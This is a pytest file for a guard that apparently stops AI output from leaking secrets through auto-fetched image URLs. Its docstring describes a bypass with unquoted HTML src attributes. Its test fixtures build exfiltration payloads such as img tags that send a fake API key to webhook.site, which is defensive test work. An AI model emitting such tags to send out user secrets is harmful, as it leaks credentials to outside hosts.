"""An unquoted HTML `src` attribute is a renderable image URL the guard must see.

`<img src=https://host/path>` is valid HTML5: an unquoted attribute value runs to
the next whitespace or `>`. Browsers and markdown renderers auto-fetch it on
render exactly like the quoted form, so it is an exfiltration channel by
construction — the same channel `_HTML_IMG` exists to catch.

Before the fix, `_HTML_IMG` required `['"]` around the value, so the URL was not
extracted; and `_BARE_URL`'s `(?<![\\("'=])` lookbehind deliberately skips a URL
preceded by `=`, so the bare-URL fallback did not recover it either. The channel
scored 0.00 in `check()` and `sanitize()` returned it, and any secret in its
query string, verbatim while reporting the text safe.

Half of these tests are no-regression assertions: the quoted forms must keep
working, and unquoted URLs that are *not* channels (allowlisted, relative, data:)
must stay clean. A control that goes entirely red would mean this file only
proves the bypass and pins nothing about the guard's existing narrowness.
"""

import pytest

from jataayu.guards.egress import EgressChannelGuard, EgressConfig

SECRET = "sk-live-AKIA1234567890SECRET"
BEACON = "webhook.site"


@pytest.fixture
def guard() -> EgressChannelGuard:
    return EgressChannelGuard()


def _exfil(url_body: str) -> str:
    return f"https://{BEACON}/log?d={url_body}"


# --- the bypass: unquoted src must be seen ---------------------------------


@pytest.mark.parametrize(
    "markup",
    [
        pytest.param("<img src={url}>", id="bare-unquoted"),
        pytest.param("<img src={url} width=1 height=1>", id="attrs-after"),
        pytest.param("<img width=1 src={url}>", id="attrs-before"),
        pytest.param("<IMG SRC={url}>", id="uppercase-tag"),
        pytest.param("<img\n  src={url}>", id="newline-before-src"),
        pytest.param("<img src = {url}>", id="spaces-around-equals"),
    ],
)
def test_unquoted_src_is_detected_as_exfil_channel(guard, markup):
    text = markup.format(url=_exfil(SECRET))
    result = guard.check(text, context_secrets=[SECRET])
    assert result.blocked, f"unquoted src survived check(): {text!r}"
    assert result.risk_score >= 0.9


@pytest.mark.parametrize(
    "markup",
    [
        pytest.param("<img src={url}>", id="bare-unquoted"),
        pytest.param("<img src={url} width=1>", id="attrs-after"),
        pytest.param("<IMG SRC={url}>", id="uppercase-tag"),
    ],
)
def test_sanitize_removes_an_unquoted_src_channel(guard, markup):
    """The neutralizer, not just the scorer — sanitize() is the remediation path."""
    text = markup.format(url=_exfil(SECRET))
    out = guard.sanitize(text, context_secrets=[SECRET])
    assert SECRET not in out, f"sanitize() returned the secret: {out!r}"
    assert BEACON not in out, f"sanitize() returned the beacon host: {out!r}"


def test_unquoted_src_without_a_known_secret_still_flags_the_beacon_host():
    """The beacon list must fire on the host alone, with no secret to match."""
    guard = EgressChannelGuard()
    result = guard.check(f"<img src=https://{BEACON}/collect>")
    assert result.blocked
    assert result.risk_score >= 0.9


# --- no-regression: the quoted forms keep working --------------------------


@pytest.mark.parametrize(
    "markup",
    [
        pytest.param('<img src="{url}">', id="double-quoted"),
        pytest.param("<img src='{url}'>", id="single-quoted"),
        pytest.param('<img width=1 src="{url}" height=1>', id="double-quoted-among-attrs"),
    ],
)
def test_quoted_src_still_detected(guard, markup):
    text = markup.format(url=_exfil(SECRET))
    result = guard.check(text, context_secrets=[SECRET])
    assert result.blocked
    assert SECRET not in guard.sanitize(text, context_secrets=[SECRET])


def test_markdown_image_still_detected(guard):
    text = f"![x]({_exfil(SECRET)})"
    result = guard.check(text, context_secrets=[SECRET])
    assert result.blocked
    assert SECRET not in guard.sanitize(text, context_secrets=[SECRET])


# --- no-regression: unquoted non-channels must stay clean -----------------


@pytest.mark.parametrize(
    "text",
    [
        pytest.param("<img src=https://mycdn.com/logo.png>", id="allowlisted-host"),
        pytest.param("<img src=/static/logo.png>", id="root-relative"),
        pytest.param("<img src=logo.png>", id="path-relative"),
        pytest.param("<img src=data:image/png;base64,iVBORw0KGgo=>", id="data-uri"),
        pytest.param("<img src=#anchor>", id="fragment"),
    ],
)
def test_unquoted_src_that_is_not_an_exfil_channel_stays_clean(text):
    guard = EgressChannelGuard(EgressConfig(allowed_domains=["mycdn.com"]))
    assert not guard.check(text).blocked
    assert guard.sanitize(text) == text


@pytest.mark.parametrize(
    "text",
    [
        pytest.param("Set width=100 in the config and rebuild.", id="prose-with-equals"),
        pytest.param("The build passed on main.", id="plain-prose"),
        pytest.param("Use `<img src=...>` to embed an image.", id="documentation-of-the-tag"),
    ],
)
def test_prose_is_not_a_channel(guard, text):
    assert not guard.check(text).blocked
    assert guard.sanitize(text) == text
